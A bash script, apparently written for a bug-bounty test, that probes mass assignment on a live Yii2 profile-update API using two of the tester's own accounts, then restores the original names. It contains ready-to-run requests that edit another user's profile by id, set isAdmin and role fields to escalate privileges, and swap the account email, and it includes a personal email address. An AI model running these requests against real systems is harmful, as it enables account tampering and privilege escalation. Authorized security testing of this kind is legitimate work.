#!/usr/bin/env bash
# mass_assign_probe.sh — Шаг 5 (часть 1): mass assignment в user/update.
#
# Гипотеза: Yii2-форма ProfileForm грузит только whitelisted-поля, но если в load()
# передан весь массив, лишние атрибуты (id, email, role, isPaid, telegram_chat_id)
# могут примениться к модели пользователя.
#
# Самый опасный сценарий: ACC1 отправляет ProfileForm[id]=44088 (id ACC2)
# и меняет имя в ЧУЖОМ профиле. Оба аккаунта НАШИ -> тест безопасен и обратим.
#
# Контроль: тот же запрос без id -> меняет СВОЁ имя (эндпоинт работает).
# Восстановление: возвращаем исходные имена в конце.
#
# Usage: bash _tools/mass_assign_probe.sh   (читать ./.ai-out/mass_assign.log)
set -u
cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
T1="$MR_ACC1_JWT"
T2="$MR_ACC2_JWT"
PAUSE=1.0

prof() { # prof <token> <label>
  printf -- '--- profile %s: ' "$2"
  curl -s -m 30 -g -H "Authorization: Bearer $1" -H "$H_BB" "$API/user/profile" \
  | python3 -c "
import sys,json
d=json.load(sys.stdin).get('data') or {}
print('id=%s name=%r email=%r isAdmin=%s isPaid=%s tg=%r' % (
  d.get('id'), d.get('name'), d.get('email'), d.get('isAdmin'), d.get('isPaid'), d.get('telegram_chat_id')))
" 2>/dev/null || echo "(parse err)"
  sleep $PAUSE
}

upd() { # upd <token> <label> <extra -F args...>
  local tok="$1" label="$2"; shift 2
  printf -- '--- %-44s ' "$label"
  curl -s -m 40 -g -X POST -H "Authorization: Bearer $tok" -H "$H_BB" \
    -F "ProfileForm[name]=$NAMEVAL" -F "ProfileForm[surname]=-" "$@" \
    "$API/user/update" -o /tmp/ma.json -w 'http=%{http_code}\n'
  printf '    %s\n' "$(head -c 300 /tmp/ma.json)"
  sleep $PAUSE
}

echo "=== MASS ASSIGNMENT PROBE $(date -Is) ==="
echo "### Состояние ДО"
prof "$T1" "ACC1"
prof "$T2" "ACC2"

echo
echo "### C. КОНТРОЛЬ: ACC1 меняет СВОЁ имя (эндпоинт рабочий?)"
NAMEVAL="CTRL-NAME-ACC1"
upd "$T1" "C1 ACC1 update (без id, своё имя)" 
prof "$T1" "ACC1 после C1"

echo
echo "### A. АТАКА: ACC1 пытается изменить профиль ACC2 через ProfileForm[id]"
NAMEVAL="MASSASSIGN-ACC2"
upd "$T1" "A1 ACC1 update + ProfileForm[id]=44088" -F "ProfileForm[id]=44088"
prof "$T2" "ACC2 после A1 (изменился?)"
prof "$T1" "ACC1 после A1 (не должен измениться)"

echo
echo "### A2. Привилегированные поля на СЕБЕ (role/isPaid/isAdmin)"
NAMEVAL="CTRL-NAME-ACC1"
upd "$T1" "A2 ACC1 + isPaid=0, isAdmin=1, role=1" \
  -F "ProfileForm[isPaid]=0" -F "ProfileForm[isAdmin]=1" -F "ProfileForm[role]=1" \
  -F "ProfileForm[telegram_chat_id]=999999999"
prof "$T1" "ACC1 после A2"

echo
echo "### A3. Смена email на чужой (ACC2) от имени ACC1"
NAMEVAL="CTRL-NAME-ACC1"
upd "$T1" "A3 ACC1 + email=ACC2" -F "ProfileForm[email]=alekparamonoff474@gmail.com"
prof "$T1" "ACC1 после A3"

echo
echo "### ВОССТАНОВЛЕНИЕ исходных значений"
NAMEVAL="OxWhitePwn"
upd "$T1" "R1 ACC1 -> исходное имя"
NAMEVAL="Александр"
upd "$T2" "R2 ACC2 -> исходное имя (если менялось)"
echo
echo "### Состояние ПОСЛЕ восстановления"
prof "$T1" "ACC1"
prof "$T2" "ACC2"

echo
echo "=== END ==="
echo "Признак mass assignment: после A1 у ACC2 name=MASSASSIGN-ACC2."
echo "Признак эскалации: после A2 у ACC1 isPaid/isAdmin изменились."
